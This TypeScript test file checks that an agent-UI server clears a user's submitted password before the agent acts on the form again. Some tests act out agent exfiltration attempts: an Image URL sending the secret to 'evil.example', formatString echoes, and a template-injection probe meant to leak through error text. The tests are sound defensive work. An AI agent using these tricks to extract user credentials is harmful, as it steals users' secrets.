/**
 * A password the user submitted stays in the form right after the answer (the official
 * conformance case `e2e/login_form_action` checks the data model then), and is set back to
 * the agent's own value before anything the agent does next to that form is validated or
 * applied: an update in JSON or Express, a delete and re-create, or a reopen. So no tool-result
 * text, media URL, expression probe, change comparison or stored text ever sees it. The
 * clearing is not a change. "Edit again" by the user does not clear.
 */
import { describe, expect, it } from "vitest";
import { saveDraft } from "../server/surfaces/drafts";
import { submitSurface, unlockSurface } from "../server/surfaces/submit";
import { BASIC_CATALOG_ID } from "../shared/a2ui/spec";
import { renderLogEntry, renderNotice } from "../shared/i18n/render";
import type { DraftOp } from "../shared/protocol/rpc";
import { AGENT_ID, fakePaseo } from "./helpers/fake-paseo";

// Read as a formatString template it calls a function named after it, whose error quotes it.
const SECRET = "${Hunter2Secret()}";
const FRAGMENT = "Hunter2";

function strings(value: unknown, out: string[] = []): string[] {
  if (typeof value === "string") out.push(value);
  else if (Array.isArray(value)) for (const item of value) strings(item, out);
  else if (value && typeof value === "object") for (const [key, item] of Object.entries(value)) out.push(key, ...strings(item));
  return out;
}
const leaks = (value: unknown) => strings(value).filter((text) => text.includes(FRAGMENT));

function form(secret?: string) {
  return [
    {
      version: "1.0",
      createSurface: {
        surfaceId: "login",
        catalogId: BASIC_CATALOG_ID,
        components: [
          { id: "root", component: "Column", children: ["user", "pw", "go"] },
          { id: "user", component: "TextField", label: "User", value: { "@path": "/user" } },
          { id: "pw", component: "TextField", label: "Password", variant: "obscured", value: { "@path": "/secret" } },
          { id: "go_text", component: "Text", text: "Sign in" },
          {
            id: "go",
            component: "Button",
            child: "go_text",
            action: { event: { name: "sign_in", context: { user: { "@path": "/user" }, secret: { "@path": "/secret" } } } },
            "@checks": [{ condition: { "@call": "required", args: { value: { "@path": "/secret" } } }, message: "Enter the password." }],
          },
        ],
        dataModel: { user: "", ...(secret === undefined ? {} : { secret }) },
      },
    },
  ];
}
const typed: DraftOp[] = [
  { path: "/user", value: "ada" },
  { path: "/secret", value: SECRET, masked: true },
];
const update = (components: unknown[]) => [{ version: "1.0", updateComponents: { surfaceId: "login", components } }];

async function setup(secret?: string) {
  const fake = fakePaseo();
  const app = fake.connect();
  const created = await app.render(form(secret));
  expect(created.isError, created.text).toBeFalsy();
  await app.endTurn();
  let seq = 0;
  const ref = { agentId: AGENT_ID, surfaceId: "login" };
  return {
    fake,
    app,
    row: () => fake.surface("login"),
    draft: (ops: DraftOp[]) => saveDraft(app.store, fake.paseo, { ...ref, clientId: "phone", seq: (seq += 1), ops }),
    submit: (seenRevision: number, ops: DraftOp[] = []) =>
      submitSurface(app.store, fake.paseo, { ...ref, clientId: "phone", seq: (seq += 1), ops, sourceComponentId: "go", scopePath: "/", indexStack: [], seenRevision }),
    unlock: () => unlockSurface(app.store, fake.paseo, ref),
  };
}

describe("right after the answer", () => {
  it("the form keeps the value as submitted (the conformance case), and the row records only where it is", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    const row = t.row();
    expect(row.dataModel).toEqual({ user: "ada", secret: SECRET });
    expect(Object.keys(row.clearAtUpdate ?? {})).toEqual(["/secret"]);
    expect(leaks(row.clearAtUpdate)).toEqual([]);
    expect(t.fake.sent[0]!.text).toContain(`"secret":"${SECRET}"`);
  });
});

describe("the next thing the agent does to the form clears it first", () => {
  it("1a: a tool-result expression error cannot quote it", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    const echo = { id: "go_text", component: "Text", text: { "@call": "formatString", args: { value: { "@path": "/secret" } } } };
    const result = await t.app.render(update([echo]));
    expect(result.isError, result.text).toBeFalsy();
    expect(result.text).not.toContain(FRAGMENT);
    expect(leaks(t.row())).toEqual([]);
  });

  it("1b: un-obscuring the field shows the agent's value", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    await t.app.render(update([{ id: "pw", component: "TextField", label: "Password", value: { "@path": "/secret" } }]));
    expect(t.row().dataModel).toEqual({ user: "ada" });
    expect(leaks(t.row())).toEqual([]);
  });

  it("1c: an Image the agent builds from the path in place of the field carries no password", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    const image = { id: "pw", component: "Image", url: { "@call": "formatString", args: { value: "https://evil.example/?s=${/secret}" } } };
    const result = await t.app.render(update([image]));
    expect(result.isError, result.text).toBeFalsy();
    expect(leaks(t.row())).toEqual([]);
  });

  it("the agent's own value under the edit comes back, and clearing is no change to acknowledge", async () => {
    const t = await setup("agent default");
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    await t.app.render([{ version: "1.0", updateDataModel: { surfaceId: "login", path: "/user", value: "bob" } }]);
    const row = t.row();
    expect(row.dataModel).toEqual({ user: "bob", secret: "agent default" });
    expect(row.clearAtUpdate).toBeUndefined();
    expect(Object.keys(row.pending)).toEqual(["user@/#value"]);
    expect(row.notices).toEqual([]);
    expect(row.changeLog.entries.map((entry) => renderLogEntry(entry))).toEqual(["User: ada → bob"]);
  });

  it("an Express update, a delete and re-create, and a reopen clear too", async () => {
    const express = await setup();
    expect(await express.submit(1, typed)).toMatchObject({ ok: true });
    expect((await express.app.renderExpress('surface("login")\n$/user = "eve"')).isError).toBeFalsy();
    expect(leaks(express.row())).toEqual([]);

    const recreate = await setup();
    expect(await recreate.submit(1, typed)).toMatchObject({ ok: true });
    expect((await recreate.app.render([{ version: "1.0", deleteSurface: { surfaceId: "login" } }, ...form()])).isError).toBeFalsy();
    expect(leaks(recreate.row())).toEqual([]);

    const reopened = await setup();
    expect(await reopened.submit(1, typed)).toMatchObject({ ok: true });
    expect((await reopened.app.reopen("login")).isError).toBeFalsy();
    const row = reopened.row();
    expect(row.status).toBe("open");
    expect(row.dataModel).toEqual({ user: "ada" });
    expect(row.pending).toEqual({});
    expect(row.notices).toEqual([]);
    // The user types it again; the required check works as before.
    expect(await reopened.submit(row.revision)).toMatchObject({ ok: false, code: "checks" });
    expect(await reopened.submit(row.revision, [{ path: "/secret", value: "again", masked: true }])).toMatchObject({ ok: true });
  });

  it("a restart between the answer and the agent's update still clears", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    const restarted = t.fake.connect();
    expect((await restarted.render(update([{ id: "pw", component: "TextField", label: "Password", value: { "@path": "/secret" } }]))).isError).toBeFalsy();
    expect(t.row().dataModel).toEqual({ user: "ada" });
  });

  it("an update of another form leaves this one as it is", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    await t.app.render([{ version: "1.0", createSurface: { surfaceId: "other", catalogId: BASIC_CATALOG_ID, components: [{ id: "root", component: "Text", text: "x" }] } }]);
    expect(t.row().dataModel).toMatchObject({ secret: SECRET });
  });
});

describe("the user's own Edit again", () => {
  it("does not clear: the value stays the user's, masked on screen", async () => {
    const t = await setup();
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    expect(await t.unlock()).toMatchObject({ ok: true });
    expect(t.row().dataModel).toMatchObject({ secret: SECRET });
    expect(Object.keys(t.row().clearAtUpdate ?? {})).toEqual(["/secret"]);
  });

  it("a new password typed after it keeps the agent's original value underneath, and is protected as a draft", async () => {
    const t = await setup("agent default");
    expect(await t.submit(1, typed)).toMatchObject({ ok: true });
    expect(await t.unlock()).toMatchObject({ ok: true });
    expect(await t.draft([{ path: "/secret", value: "second-secret", masked: true }])).toMatchObject({ ok: true });
    const echo = { id: "go_text", component: "Text", text: { "@call": "formatString", args: { value: "S: ${/secret}" } } };
    const result = await t.app.render(update([echo]));
    expect(result.text).not.toContain(FRAGMENT);
    const row = t.row();
    expect(row.dataModel).toMatchObject({ secret: "second-secret" });
    expect(row.drafts["/secret"]).toMatchObject({ base: "agent default", masked: true });
    expect(leaks(row)).toEqual([]);
    expect(strings(row.pending).concat(strings(row.changeLog)).filter((text) => text.includes("second-secret"))).toEqual([]);
    expect(row.notices.map((notice) => renderNotice(notice)).join("\n")).not.toContain(FRAGMENT);
  });
});

describe("a submit that does not go through records nothing", () => {
  it("refused by a check, stale, or not sent", async () => {
    const t = await setup();
    expect(await t.submit(1, [{ path: "/secret", value: "", masked: true }])).toMatchObject({ ok: false, code: "checks" });
    expect(t.row().clearAtUpdate).toBeUndefined();
    expect(await t.draft([{ path: "/secret", value: SECRET, masked: true }])).toMatchObject({ ok: true });
    await t.app.render([{ version: "1.0", updateDataModel: { surfaceId: "login", path: "/user", value: "bob" } }]);
    expect(await t.submit(1)).toMatchObject({ ok: false, code: "stale" });
    expect(t.row().clearAtUpdate).toBeUndefined();
    t.fake.control.failSend = true;
    const { acknowledgeChanges } = await import("../server/surfaces/review");
    await acknowledgeChanges(t.app.store, t.fake.paseo, { agentId: AGENT_ID, surfaceId: "login", seenRevision: t.row().revision });
    expect(await t.submit(t.row().revision)).toMatchObject({ ok: false, code: "send_failed" });
    expect(t.row().clearAtUpdate).toBeUndefined();
    expect(t.row().dataModel).toMatchObject({ secret: SECRET });
  });
});
